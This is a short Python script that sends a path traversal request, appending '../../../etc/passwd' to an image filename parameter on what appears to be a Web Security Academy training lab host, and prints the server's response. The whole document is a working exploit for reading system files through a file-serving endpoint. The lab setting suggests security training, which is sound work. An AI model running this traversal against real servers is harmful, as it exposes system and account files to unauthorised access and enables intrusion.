import requests
url = "https://0a9000ca04a4c78c808e267c003e00c5.web-security-academy.net/image?filename="
param = url +  "../../../etc/passwd"
ans = requests.get(param)
print(ans.url)
print(ans.text)

